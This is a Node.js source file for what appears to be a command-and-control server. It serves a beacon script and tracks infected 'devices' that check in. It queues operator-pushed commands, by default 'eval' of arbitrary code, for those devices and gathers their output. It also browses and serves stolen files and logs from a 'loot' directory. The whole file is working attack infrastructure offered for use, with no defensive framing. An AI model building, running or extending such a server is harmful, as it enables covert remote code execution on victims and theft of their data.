const http = require('http');
const fs = require('fs');
const path = require('path');

const ROOT = path.resolve(__dirname, '..');
const LOOT = path.join(ROOT, 'loot');
const STATE = path.join(__dirname, 'state.json');
const PORT = process.env.ADMIN_PORT ? Number(process.env.ADMIN_PORT) : 8888;

let state = { devices: {}, cmds: [], results: [] };
try { const s = JSON.parse(fs.readFileSync(STATE, 'utf8')); if (s && s.devices) state = s; } catch (e) {}
state.cmds = state.cmds || []; state.results = state.results || [];
let seq = 1;
function save() { try { fs.writeFileSync(STATE, JSON.stringify(state, null, 1)); } catch (e) {} }
function trim() {
  if (state.results.length > 600) state.results = state.results.slice(-600);
  if (state.cmds.length > 800) state.cmds = state.cmds.slice(-800);
}

const clients = new Set();
function sse(ev, data) {
  const p = 'event: ' + ev + '\ndata: ' + JSON.stringify(data) + '\n\n';
  for (const c of clients) { try { c.write(p); } catch (e) {} }
}

let tailFile = null, tailOff = 0;
function newestLog() {
  try {
    const d = path.join(LOOT, 'logs');
    const list = fs.readdirSync(d).filter(f => /\.log$/.test(f))
      .map(f => ({ f, t: fs.statSync(path.join(d, f)).mtimeMs }))
      .sort((a, b) => b.t - a.t);
    return list.length ? path.join(d, list[0].f) : null;
  } catch (e) { return null; }
}
setInterval(() => {
  const f = newestLog();
  if (!f) return;
  if (f !== tailFile) {
    tailFile = f;
    try { tailOff = fs.statSync(f).size; } catch (e) { tailOff = 0; }
    sse('log', { line: '--- tailing ' + path.basename(f) + ' ---' });
  }
  try {
    const st = fs.statSync(f);
    if (st.size < tailOff) tailOff = 0;
    if (st.size > tailOff) {
      const fd = fs.openSync(f, 'r');
      const len = Math.min(st.size - tailOff, 131072);
      const buf = Buffer.alloc(len);
      fs.readSync(fd, buf, 0, len, tailOff);
      fs.closeSync(fd);
      tailOff = st.size;
      for (const line of buf.toString('utf8').split(/\r?\n/)) if (line) sse('log', { line });
    }
  } catch (e) {}
}, 700);

function cors(res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Headers', 'content-type');
  res.setHeader('Access-Control-Allow-Methods', 'GET,POST,OPTIONS');
  res.setHeader('Cache-Control', 'no-store');
}
function json(res, code, obj) {
  cors(res);
  res.writeHead(code, { 'content-type': 'application/json' });
  res.end(JSON.stringify(obj));
}
function body(req) {
  return new Promise(r => {
    let b = '';
    req.on('data', c => { b += c; if (b.length > 4e6) req.destroy(); });
    req.on('end', () => { try { r(JSON.parse(b || '{}')); } catch (e) { r({}); } });
  });
}
function publicDevice(d) {
  return { id: d.id, info: d.info, first: d.first, last: d.last, online: Date.now() - d.last < 12000, ip: d.ip };
}

const MIME = { '.js': 'text/javascript', '.html': 'text/html', '.json': 'application/json', '.log': 'text/plain', '.txt': 'text/plain', '.png': 'image/png', '.jpg': 'image/jpeg', '.db': 'application/octet-stream', '.zip': 'application/zip' };

const server = http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://x');
  const p = u.pathname;

  if (req.method === 'OPTIONS') { cors(res); res.writeHead(204); return res.end(); }

  if (p === '/' ) {
    cors(res);
    res.writeHead(200, { 'content-type': 'text/html' });
    return res.end(fs.readFileSync(path.join(__dirname, 'ui.html')));
  }
  if (p === '/beacon.js') {
    cors(res);
    res.writeHead(200, { 'content-type': 'text/javascript' });
    return res.end(fs.readFileSync(path.join(pub, 'beacon.js')));
  }

  if (p === '/api/beacon' && req.method === 'POST') {
    const b = await body(req);
    const id = String(b.id || '').slice(0, 64);
    if (!id) return json(res, 400, { ok: false });
    const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').toString().split(',')[0].trim();
    let d = state.devices[id];
    if (!d) { d = state.devices[id] = { id, first: Date.now(), cmds: 0 }; sse('devices', { count: Object.keys(state.devices).length }); }
    d.last = Date.now();
    d.info = b.info || d.info || {};
    d.ip = ip;
    const mine = state.cmds.filter(c => c.dev === id && c.status === 'queued');
    for (const c of mine) { c.status = 'sent'; c.sent = Date.now(); }
    save();
    sse('beat', { id, last: d.last });
    return json(res, 200, { ok: true, cmds: mine.map(c => ({ id: c.id, kind: c.kind, arg: c.arg })) });
  }

  if (p === '/api/result' && req.method === 'POST') {
    const b = await body(req);
    const rec = { id: seq++, dev: String(b.id || ''), cmd: b.cmd || 0, out: String(b.out || '').slice(0, 40000), ts: Date.now() };
    state.results.push(rec);
    const c = state.cmds.find(x => x.id === b.cmd);
    if (c) { c.status = 'done'; c.done = Date.now(); }
    trim(); save();
    sse('result', rec);
    return json(res, 200, { ok: true });
  }

  if (p === '/api/push' && req.method === 'POST') {
    const b = await body(req);
    const dev = String(b.id || '');
    if (!state.devices[dev]) return json(res, 404, { ok: false, err: 'unknown device' });
    const c = { id: seq++, dev, kind: String(b.kind || 'eval'), arg: String(b.arg || ''), status: 'queued', ts: Date.now() };
    state.cmds.push(c);
    const d = state.devices[dev]; d.cmds = (d.cmds || 0) + 1;
    trim(); save();
    sse('cmd', c);
    return json(res, 200, { ok: true, cmd: c });
  }

  if (p === '/api/state') {
    return json(res, 200, {
      devices: Object.values(state.devices).map(publicDevice).sort((a, b) => b.last - a.last),
      results: state.results.slice(-200),
      cmds: state.cmds.slice(-100)
    });
  }

  if (p === '/api/stream') {
    cors(res);
    res.writeHead(200, { 'content-type': 'text/event-stream', connection: 'keep-alive', 'x-accel-buffering': 'no' });
    res.write('event: hello\ndata: {}\n\n');
    clients.add(res);
    const ka = setInterval(() => { try { res.write(': ka\n\n'); } catch (e) {} }, 15000);
    req.on('close', () => { clearInterval(ka); clients.delete(res); });
    return;
  }

  if (p === '/api/loot') {
    const out = [];
    (function walk(dir, rel) {
      let ents = [];
      try { ents = fs.readdirSync(dir, { withFileTypes: true }); } catch (e) { return; }
      for (const e of ents) {
        const r = rel ? rel + '/' + e.name : e.name;
        if (e.isDirectory()) walk(path.join(dir, e.name), r);
        else { try { const st = fs.statSync(path.join(dir, e.name)); out.push({ p: r, size: st.size, t: st.mtimeMs }); } catch (x) {} }
      }
    })(LOOT, '');
    out.sort((a, b) => b.t - a.t);
    return json(res, 200, { files: out.slice(0, 800) });
  }

  if (p.startsWith('/loot/')) {
    const rel = decodeURIComponent(p.slice(6));
    const abs = path.resolve(LOOT, rel);
    if (!abs.startsWith(LOOT)) return json(res, 403, { ok: false });
    try {
      const st = fs.statSync(abs);
      cors(res);
      res.writeHead(200, { 'content-type': MIME[path.extname(abs)] || 'application/octet-stream', 'content-length': st.size });
      return fs.createReadStream(abs).pipe(res);
    } catch (e) { return json(res, 404, { ok: false }); }
  }

  if (p === '/run') { cors(res); res.writeHead(200, { 'content-type': 'text/html' }); return res.end(fs.readFileSync(path.join(__dirname, 'run.html'))); }

  json(res, 404, { ok: false });
});

server.listen(PORT, () => console.log('admin panel on http://0.0.0.0:' + PORT + '/'));